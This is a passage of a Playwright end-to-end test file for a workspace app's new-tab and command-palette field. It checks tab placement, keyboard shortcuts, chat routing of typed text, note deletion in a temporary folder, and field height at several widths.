    await expect(page.getByTestId("project-window").getByText("why does the cloud stutter?").first()).toBeVisible();
    expect(await page.evaluate(() => (window as unknown as { __skeletons: number }).__skeletons), "frames of skeleton").toBe(0);
  });

  test("NEWTAB-ARC-05b: in the app's own row the tab becomes the chat in its place", async ({ page, request }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-05" });
    const chat = await recordChat(page);
    const blank = "browser:arc-app-blank";
    const ids = [TAB_GUIDE.id, blank, TAB_DOCS.id];
    const openedAt = Date.now();
    await seedPaneStore(request, () => ({
      panes: Object.fromEntries(ids.map((id) => [id, { id, type: "browser", title: id === blank ? "" : id, openedAt }])),
      groups: { "group:default": { id: "group:default", paneIds: ids, splitRatio: 1, splitAxis: "horizontal" } },
      projects: {},
      groupOrder: ["group:default"],
      closedStack: [],
    }));
    await goToApp(page);
    const tabs = page.locator('[data-testid^="pane-tab-"][data-pane-id]');
    const order = () => tabs.evaluateAll((els) => els.map((el) => (el as HTMLElement).dataset.paneId ?? ""));
    await tabs.and(page.locator(`[data-pane-id="${blank}"]`)).first().click();
    const input = page.locator('[data-browser-pane="arc-app-blank"]').getByTestId("browser-new-tab-input");
    await expect(input).toBeFocused({ timeout: 15_000 });
    await input.fill("a question from the row");
    await input.press("ControlOrMeta+Enter");
    await expect.poll(() => chat.sent.length, { timeout: 20_000 }).toBe(1);
    await expect.poll(order).toEqual([TAB_GUIDE.id, expect.not.stringMatching(/^(browser|draft):/), TAB_DOCS.id]);
  });

  test("NEWTAB-ARC-04b: deleting the note removes it from the project", async ({ request }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-04" });
    // Self-sufficient on purpose: a retry re-runs beforeAll with a fresh
    // folder, orphaning whatever the creation test wrote, so this test writes
    // its own note first — the same bytes a new-tab note is, through the same
    // save route the page uses — plus any note the creation test left behind
    // in this same folder. What is measured is the deletion, through the same
    // route the explorer deletes with; the tree refreshing itself is FILE-01
    // territory, already held elsewhere.
    const own = `arc-nota-b4-${Date.now()}.md`;
    const saved = await request.post("/api/files/save", {
      data: { path: `${tmpDir}/${own}`, content: "nota da cancellare" },
    });
    expect(saved.ok()).toBe(true);
    const flat = await request.get(`/api/files/flat?path=${encodeURIComponent(tmpDir)}&maxFiles=2000`);
    expect(flat.ok()).toBe(true);
    const notes = [own, ...((await flat.json()) as { files: string[] }).files.filter(
      (f) => f.startsWith("arc-nota-") && f.endsWith(".md") && f !== own,
    )];
    for (const note of notes) {
      const deleted = await request.delete("/api/files/delete", { data: { path: `${tmpDir}/${note}` } });
      expect(deleted.ok()).toBe(true);
    }
    // Gone from the listing…
    await expect
      .poll(async () => {
        const again = await request.get(`/api/files/flat?path=${encodeURIComponent(tmpDir)}&maxFiles=2000`);
        if (!again.ok()) return ["unlisted"];
        return ((await again.json()) as { files: string[] }).files.filter(
          (f) => f.startsWith("arc-nota-") && f.endsWith(".md"),
        );
      }, { timeout: 10_000 })
      .toEqual([]);
    // …and unreadable.
    await expect
      .poll(
        async () =>
          (await request.get(`/api/files/content?path=${encodeURIComponent(`${tmpDir}/${own}`)}`)).status(),
        { timeout: 10_000 },
      )
      .toBe(404);
  });
  // ── The same field from everywhere (NEWTAB-ARC-06) ────────────────────────

  const over = (page: Page) => page.getByTestId("command-palette");
  /** What a list says, row by row, without the seat that says it. */
  const rowsOf = (scope: Locator) => scope.locator('[data-testid="new-tab-rows"] [data-testid="new-tab-row"]')
    .evaluateAll((els) => els.map((el) => `${(el as HTMLElement).dataset.kind}:${(el as HTMLElement).dataset.value}`));

  test("NEWTAB-ARC-06: ⌘T opens the field here, and no key typed after it is lost", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-06" });
    await openNewTab(page, browserProcessPageV2);
    const before = await tabsOf(page);
    await page.keyboard.press("Meta+t");
    await page.keyboard.type("straight away");
    await expect.poll(async () => (await tabsOf(page)).length).toBeGreaterThan(before.length);
    // One press, one tab.
    await page.keyboard.press("Shift");
    expect(await tabsOf(page)).toHaveLength(before.length + 1);
    const id = (await tabsOf(page)).find((t) => !before.includes(t))!;
    await expect(page.locator(`[data-browser-pane="${id.replace("browser:", "")}"]`).getByTestId("browser-new-tab-input")).toHaveValue("straight away");
  });

  test("NEWTAB-ARC-06g: ⌘T opens beside the tab in front, in its row, never in a column of its own", async ({ page, request }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-06" });
    await resetPaneStore(request, [freeChat]);
    await goToApp(page);
    const bars = page.locator('[role="main"] [data-testid="panel-tab-bar"]:visible');
    const tabs = bars.locator('[data-testid^="pane-tab-"][data-pane-id]');
    await expect(tabs).toHaveCount(1, { timeout: 15_000 });
    for (const [key, n] of [["Meta+t", 2], ["Meta+n", 3]] as const) {
      await page.keyboard.press(key);
      await expect(page.locator('[data-testid="browser-new-tab-input"]:visible')).toBeFocused({ timeout: 10_000 });
      await expect(tabs, key).toHaveCount(n);
      await expect(bars, `${key}: one row`).toHaveCount(1);
    }
  });

  test("NEWTAB-ARC-06b: ⌘K is the same field over the page, with the same rows for the same text", async ({ page, browserProcessPageV2 }) => {
    test.slow(); test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-06" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    await expect(scope.getByTestId("new-tab-scripts")).toContainText("arc:hello");
    const input = scope.getByTestId("browser-new-tab-input");
    for (const text of ["arc:hello", "GUIDE.md", "example.it", "touch arc-ran && ls", "guide"]) {
      await input.fill(text);
      await expect(scope.getByTestId("new-tab-row").first()).toBeVisible();
      if (text === "GUIDE.md") await expect(active(scope)).toHaveAttribute("data-kind", "file");
      const inTab = await rowsOf(scope);
      await input.fill("");
      await page.keyboard.press("Meta+k");
      await over(page).getByTestId("browser-new-tab-input").fill(text);
      await expect.poll(() => rowsOf(over(page)), { message: text }).toEqual(inTab);
      await page.keyboard.press("Escape");
      await expect(over(page)).toHaveCount(0);
    }
  });

  test("NEWTAB-ARC-06c: what is chosen over the page opens in a tab of its own, and the page stays", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-06" });
    await openNewTab(page, browserProcessPageV2);
    const before = await tabsOf(page);
    await page.keyboard.press("Meta+p");
    await expect(over(page)).toHaveAttribute("data-scope", "files");
    await over(page).getByTestId("browser-new-tab-input").fill("guide");
    const file = over(page).locator('[data-testid="new-tab-row"][data-kind="file"]');
    await expect(file.first()).toHaveAttribute("data-value", "GUIDE.md");
    await page.keyboard.press("Enter");
    await expect(over(page)).toHaveCount(0);
    await expect(page.locator('[data-testid="file-pane"] .cm-content')).toContainText("The guide", { timeout: 20_000 });
    const after = await tabsOf(page);
    expect(after, "every tab that was there is still there").toEqual(expect.arrayContaining(before));
    expect(after).toHaveLength(before.length + 1);
  });

  test("NEWTAB-ARC-06d: over the page a command nobody declared goes to the chat too", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-06" }, { type: "spec", description: "NEWTAB-ARC-03" });
    const chat = await recordChat(page);
    const terminals: string[] = [];
    page.on("request", (r) => { if (r.method() === "POST" && r.url().includes("/api/terminal/sessions")) terminals.push(r.url()); });
    await openNewTab(page, browserProcessPageV2);
    await page.keyboard.press("Meta+k");
    const input = over(page).getByTestId("browser-new-tab-input");
    for (const text of ["touch arc-ran && ls", "$this->name fails"]) {
      await input.fill(text);
      await expect(active(over(page)), text).toHaveAttribute("data-kind", "ask");
    }
    await page.keyboard.press("Enter");
    await expect.poll(() => chat.sent.length, { timeout: 20_000 }).toBe(1);
    expect(chat.sent[0]).toContain("$this->name fails");
    expect(terminals).toEqual([]);
    await expect(over(page)).toHaveCount(0);
  });

  test("NEWTAB-ARC-06f: over the page it opens empty every time, and undo gives back the text", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-06" });
    await openNewTab(page, browserProcessPageV2);
    const input = over(page).getByTestId("browser-new-tab-input");
    await page.keyboard.press("Meta+p");
    await input.fill("guide");
    await page.keyboard.press("Meta+p");
    await expect(over(page)).toHaveCount(0);
    await page.keyboard.press("Meta+k");
    await expect(input).toHaveValue("");
    await input.press("Meta+z");
    await expect(input).toHaveValue("guide");
  });

  test("NEWTAB-ARC-01j: an empty field is as tall as its words at every width the window takes", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-01" });
    const { scope } = await openNewTab(page, browserProcessPageV2);
    const input = scope.getByTestId("browser-new-tab-input");
    // Two lines at most, where the words wrap: measured in a pane still being laid out it was 346px.
    for (const width of [768, 375, 1440, 375]) {
      await page.setViewportSize({ width, height: 812 });
      await expect(input).toBeVisible();
      await expect.poll(async () => (await input.boundingBox())?.height ?? 999, { message: `at ${width}` }).toBeLessThan(80);
    }
  });

  test("NEWTAB-ARC-06e: the theme, the layout and every form are found by name", async ({ page, browserProcessPageV2 }) => {
    test.info().annotations.push({ type: "spec", description: "NEWTAB-ARC-06" });
    await openNewTab(page, browserProcessPageV2);
    await page.keyboard.press("Meta+k");
    const input = over(page).getByTestId("browser-new-tab-input");
    const action = (id: string) => over(page).locator(`[data-testid="new-tab-row"][data-kind="action"][data-value="${id}"]`);
    for (const [text, id] of [["tema", "theme"], ["pannelli", "reset-panels"], ["worktree", "home-worktrees"], ["regole", "home-mailRules"]] as const) {
      await input.fill(text);
      await expect(action(id), text).toHaveCount(1);
    }
    await input.fill("provider");
    await expect(over(page).locator('[data-testid="new-tab-row"][data-kind="place"][data-value="providers"]')).toHaveCount(1);
    await expect(action("home-providers")).toHaveCount(0);
    await input.fill("cambia tema");
    const hint = action("theme");
    const was = await hint.textContent();
    await hint.click();
    await expect(over(page), "done, and out of the way").toHaveCount(0);
    await page.keyboard.press("Meta+k");
    await input.fill("cambia tema");
    await expect(action("theme"), "the row says the theme that is now on").not.toHaveText(was!);
  });
});
